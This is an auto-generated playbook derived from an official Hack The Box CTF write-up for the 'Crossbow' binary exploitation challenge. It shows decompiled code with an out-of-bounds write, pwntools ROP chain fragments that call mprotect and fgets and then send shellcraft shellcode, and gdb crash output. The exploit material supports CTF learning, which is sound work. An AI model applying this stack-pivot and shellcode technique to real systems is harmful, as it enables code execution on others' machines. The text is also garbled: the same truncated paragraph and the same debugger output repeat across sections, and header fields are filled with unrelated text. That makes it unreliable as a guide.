# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A97D384948F1B0BA`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: pwn/[Easy] Crossbow/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Easy]%20Crossbow/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Crossbow ​ 26th Dec 2024 / Document No. DYY.102.XX ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Easy ​ Classification: Official

## Concept

Crossbow ​ 26th Dec 2024 / Document No. DYY.102.XX ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Easy ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic C, ROP.

## Tools

python, gdb, checksec, file

## Phases

### analysis: Disassembly

Starting with main(): There is an interesting call to training(). Nothing but an intro function to target_dummy(). As observed, the code allows an out-of-bounds (OOB) write because we have control over idx, the buffer index, and there is no validation for this value. Additionally, since idx is a signed integer, we can input negative values. By doing so, we can overwrite the saved $rbp value of the stack frame with a heap pointer to our input. Consequently, when the function concludes, the leave

```c
004013ed  int64_t main()

004013ed  {
0040140e      setvbuf(&__stdin_FILE, 0, 2, 0);
0040142c      setvbuf(&__stdout_FILE, 0, 2, 0);
00401436      alarm(0x1312);
0040143b      banner();
00401445      training();
00401450      return 0;
004013ed  }
```

### analysis: Disassembly (command 2)

Starting with main(): There is an interesting call to training(). Nothing but an intro function to target_dummy(). As observed, the code allows an out-of-bounds (OOB) write because we have control over idx, the buffer index, and there is no validation for this value. Additionally, since idx is a signed integer, we can input negative values. By doing so, we can overwrite the saved $rbp value of the stack frame with a heap pointer to our input. Consequently, when the function concludes, the leave

```c
0040136e  uint64_t training()

0040136e  {
004013a7      printf("%s\n[%sSir Alaric%s]: You only h…", 0);
004013b3      void var_28;
004013b3      target_dummy(&var_28);
004013ec      return printf("%s\n[%sSir Alaric%s]: That was q…", 0);
0040136e  }
```

### analysis: Disassembly (command 3)

Starting with main(): There is an interesting call to training(). Nothing but an intro function to target_dummy(). As observed, the code allows an out-of-bounds (OOB) write because we have control over idx, the buffer index, and there is no validation for this value. Additionally, since idx is a signed integer, we can input negative values. By doing so, we can overwrite the saved $rbp value of the stack frame with a heap pointer to our input. Consequently, when the function concludes, the leave

```c
004011bf  void* target_dummy(void* arg1)

004011bf  {
004011fd      printf("%s\n[%sSir Alaric%s]: Select tar…", 0);
004011fd      
00401220      if (__isoc99_scanf("%d%*c", 0) != 1)
00401220      {
0040124f          printf("%s\n[%sSir Alaric%s]: Are you ai…", 0);
00401259          exit(0x520);
00401259          /* no return */
00401220      }
00401220      
0040126f      int32_t var_1c;
0040126f      void** idx = ((((int64_t)var_1c) << 3) + arg1);
00401282      *(uint64_t*)idx = calloc(1, 0x80);
00401282      
0040128b      if (*(uint64_t*)idx == 0)
0040128b      {
004012ba          printf("%s\n[%sSir Alaric%s]: We do not …", 0);
004012c4          exit(0x1b39);
004012c4          /* no return */
0040128b      }
0040128b      
004012f6      printf("%s\n[%sSir Alaric%s]: Give me yo…", 0);
00401321      void* result = fgets(*(uint64_t*)((char*)arg1 + (((int64_t)var_1c) << 3)), 0x80, &__stdin_FILE);
00401321      
00401329      if (result != 0)
0040136d          return result;
0040136d      
00401358      printf("%s\n[%sSir Alaric%s]: Is this th…", 0);
00401362      exit(0x45);
00401362      /* no return */
004011bf  }
```

### analysis: Debugging

If we enter an OOB value like -2, we see that we overwrite rbp. Once we successfully pivot the stack to a user-controlled area, we can chain a ROP sequence using the available gadgets in the binary. Since the binary is statically linked, a ret2libc approach isn't an option. Instead, we need to craft an execve("/bin/sh", NULL, NULL) system call to achieve code execution. Before doing that, we need to make the bss executable, so we can store the payload there. We can call mprotect to do so. After

```python
# mprotect
pl  = b'w3th4nds'
pl += p64(rop.rdi[0])
pl += p64(e.bss())
pl += p64(rop.rsi[0])
pl += p64(0x1000)
pl += p64(rop.rdx[0])
pl += p64(0x7)
pl += p64(e.sym.mprotect)
```

**Expected:** [Sir Alaric]: Select target to shoot: -2

[Sir Alaric]: Give me your best warcry!!

> AAAABBBBCCCC

[Sir Alaric]: That was quite a shot!!

Program received signal SIGSEGV, Segmentation fault.
0x0000000a43434343 in ?? ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]────────────────────────────────────────────
*RAX  0x3d
 RBX  1
*RCX  0x3d
*RDX  0
*RDI  0x3d
*RSI  0
*R8   0x1c
*R9   0x3d
*R10  7
*R11  0x202
 R12  0x4013ed (main) ◂— endbr64 
 R13  0x7fffffffde78 —▸ 0x7fffffffe1e9 ◂— 'SYSTEMD_EXEC_PID=3636'
 R14  0
 R15  0
*RBP  0x4242424241414141 ('AAAABBBB')
*RSP  0x7ffff7ff8060 ◂— 0
*RIP  0xa43434343
─────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]─────────────────────────────────────────────────────
Invalid address 0xa43434343

──────────────────────────────────────────────────────────────────[ STACK ]──────────────────────────────────

### analysis: Debugging (command 2)

If we enter an OOB value like -2, we see that we overwrite rbp. Once we successfully pivot the stack to a user-controlled area, we can chain a ROP sequence using the available gadgets in the binary. Since the binary is statically linked, a ret2libc approach isn't an option. Instead, we need to craft an execve("/bin/sh", NULL, NULL) system call to achieve code execution. Before doing that, we need to make the bss executable, so we can store the payload there. We can call mprotect to do so. After

```python
# fgets
pl += p64(rop.rdi[0])
pl += p64(e.bss(off))
pl += p64(rop.rsi[0])
pl += p64(0x80)
pl += p64(rop.rdx[0])
pl += p64(e.sym.__stdin_FILE)
pl += p64(e.sym.fgets)
```

**Expected:** [Sir Alaric]: Select target to shoot: -2

[Sir Alaric]: Give me your best warcry!!

> AAAABBBBCCCC

[Sir Alaric]: That was quite a shot!!

Program received signal SIGSEGV, Segmentation fault.
0x0000000a43434343 in ?? ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]────────────────────────────────────────────
*RAX  0x3d
 RBX  1
*RCX  0x3d
*RDX  0
*RDI  0x3d
*RSI  0
*R8   0x1c
*R9   0x3d
*R10  7
*R11  0x202
 R12  0x4013ed (main) ◂— endbr64 
 R13  0x7fffffffde78 —▸ 0x7fffffffe1e9 ◂— 'SYSTEMD_EXEC_PID=3636'
 R14  0
 R15  0
*RBP  0x4242424241414141 ('AAAABBBB')
*RSP  0x7ffff7ff8060 ◂— 0
*RIP  0xa43434343
─────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]─────────────────────────────────────────────────────
Invalid address 0xa43434343

──────────────────────────────────────────────────────────────────[ STACK ]──────────────────────────────────

### analysis: Debugging (command 3)

If we enter an OOB value like -2, we see that we overwrite rbp. Once we successfully pivot the stack to a user-controlled area, we can chain a ROP sequence using the available gadgets in the binary. Since the binary is statically linked, a ret2libc approach isn't an option. Instead, we need to craft an execve("/bin/sh", NULL, NULL) system call to achieve code execution. Before doing that, we need to make the bss executable, so we can store the payload there. We can call mprotect to do so. After

```python
r.sendline(asm(shellcraft.sh()))
```

**Expected:** [Sir Alaric]: Select target to shoot: -2

[Sir Alaric]: Give me your best warcry!!

> AAAABBBBCCCC

[Sir Alaric]: That was quite a shot!!

Program received signal SIGSEGV, Segmentation fault.
0x0000000a43434343 in ?? ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]────────────────────────────────────────────
*RAX  0x3d
 RBX  1
*RCX  0x3d
*RDX  0
*RDI  0x3d
*RSI  0
*R8   0x1c
*R9   0x3d
*R10  7
*R11  0x202
 R12  0x4013ed (main) ◂— endbr64 
 R13  0x7fffffffde78 —▸ 0x7fffffffe1e9 ◂— 'SYSTEMD_EXEC_PID=3636'
 R14  0
 R15  0
*RBP  0x4242424241414141 ('AAAABBBB')
*RSP  0x7ffff7ff8060 ◂— 0
*RIP  0xa43434343
─────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]─────────────────────────────────────────────────────
Invalid address 0xa43434343

──────────────────────────────────────────────────────────────────[ STACK ]──────────────────────────────────

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `pwn/[Easy] Crossbow/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Easy]%20Crossbow/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
